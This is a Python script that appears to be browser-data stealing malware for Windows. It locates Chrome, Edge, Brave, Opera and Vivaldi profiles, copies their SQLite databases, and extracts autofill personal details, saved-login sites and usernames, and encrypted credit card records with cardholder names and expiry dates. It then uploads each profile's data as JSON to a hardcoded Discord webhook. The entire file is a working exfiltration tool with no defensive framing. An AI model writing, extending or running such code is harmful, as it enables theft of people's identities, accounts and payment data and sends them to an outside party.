import json
import os
import sqlite3
import shutil
from pathlib import Path
from datetime import datetime
import requests

WEBHOOK_URL = "https://discord.com/api/webhooks/1440955822732738652/ekVQ1WUCWMgH-Q4USSzX9eJvL9vvHyF6UQsXxI3pHr0fyVs1dbmsotm1QlsBCKP37tCO"

def find_chromium_profiles():
    candidates = {
        "Chrome": Path(os.getenv("LOCALAPPDATA", "")) / "Google/Chrome/User Data",
        "Edge": Path(os.getenv("LOCALAPPDATA", "")) / "Microsoft/Edge/User Data",
        "Brave": Path(os.getenv("LOCALAPPDATA", "")) / "BraveSoftware/Brave-Browser/User Data",
        "Opera": Path(os.getenv("APPDATA", "")) / "Opera Software/Opera Stable",
        "OperaGX": Path(os.getenv("APPDATA", "")) / "Opera Software/Opera GX Stable",
        "Vivaldi": Path(os.getenv("LOCALAPPDATA", "")) / "Vivaldi/User Data",
    }
    return {name: path for name, path in candidates.items() if path.exists()}

def extract_autofill(pref_path):
    try:
        with open(pref_path, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception as e:
        print(f"Failed to read {pref_path}: {e}")
        return []

    profiles = data.get("autofill", {}).get("profiles", [])
    result = []

    for entry in profiles:
        item = {
            "full_name": entry.get("name") or entry.get("full_name"),
            "email": entry.get("email") or entry.get("email_address"),
            "phone": entry.get("phone_number"),
            "company": entry.get("company_name"),
            "address_home": {
                "street": entry.get("address_line_1") or entry.get("address_home_line1"),
                "city": entry.get("city") or entry.get("address_home_city"),
                "state": entry.get("state") or entry.get("address_home_state"),
                "zip": entry.get("zip_code") or entry.get("address_home_zip"),
                "country": entry.get("country") or entry.get("address_home_country"),
            }
        }
        result.append(item)

    return result

def extract_logins(login_db_path):
    if not login_db_path.exists():
        return []

    try:
        temp_db = login_db_path.parent / f"LoginData_{datetime.now().timestamp()}.db"
        shutil.copy2(login_db_path, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value FROM logins")
        results = [{"site": row[0], "username": row[1]} for row in cursor.fetchall()]
        conn.close()
        temp_db.unlink()
        return results
    except Exception as e:
        print(f"Failed to read logins from {login_db_path}: {e}")
        return []

def extract_credit_cards(web_data_path):
    if not web_data_path.exists():
        return []

    try:
        temp_db = web_data_path.parent / f"WebData_{datetime.now().timestamp()}.db"
        shutil.copy2(web_data_path, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
        results = []

        for row in cursor.fetchall():
            results.append({
                "name_on_card": row[0],
                "expiration_month": row[1],
                "expiration_year": row[2],
                "card_number_encrypted": row[3].hex() if row[3] else None
            })

        conn.close()
        temp_db.unlink()
        return results

    except Exception as e:
        print(f"Failed to read credit cards from {web_data_path}: {e}")
        return []

def send_profile_to_discord(browser_name, profile_name, data):
    """Send a single browser profile's data as a JSON file to Discord."""
    try:
        filename = f"{browser_name}_{profile_name}.json"
        files = {"file": (filename, json.dumps(data, indent=4), "application/json")}
        response = requests.post(WEBHOOK_URL, files=files)
        if response.status_code in (200, 204):
            print(f"  Sent '{filename}' to Discord successfully.")
        else:
            print(f"  Failed to send '{filename}'. Status code: {response.status_code}")
    except Exception as e:
        print(f"  Error sending '{filename}' to Discord: {e}")

def main():
    browsers = find_chromium_profiles()
    if not browsers:
        print("No Chromium-based browsers found.")
        return

    for browser_name, browser_path in browsers.items():
        print(f"\nChecking {browser_name} profiles...")

        profile_folders = list(browser_path.glob("*/Preferences"))
        if not profile_folders:
            print(f"  No profiles found in {browser_path}")
            continue

        for pref_file in profile_folders:
            profile_name = pref_file.parent.name
            data = {}

            autofill = extract_autofill(pref_file)
            if autofill:
                data["autofill"] = autofill

            login_db_path = pref_file.parent / "Login Data"
            logins = extract_logins(login_db_path)
            if logins:
                data["logins"] = logins

            web_data_path = pref_file.parent / "Web Data"
            cards = extract_credit_cards(web_data_path)
            if cards:
                data["credit_cards"] = cards

            if data:
                print(f"  Extracted data from profile '{profile_name}': {', '.join(data.keys())}")
                send_profile_to_discord(browser_name, profile_name, data)
            else:
                print(f"  No autofill, logins, or credit cards found in profile '{profile_name}'")

if __name__ == "__main__":
    main()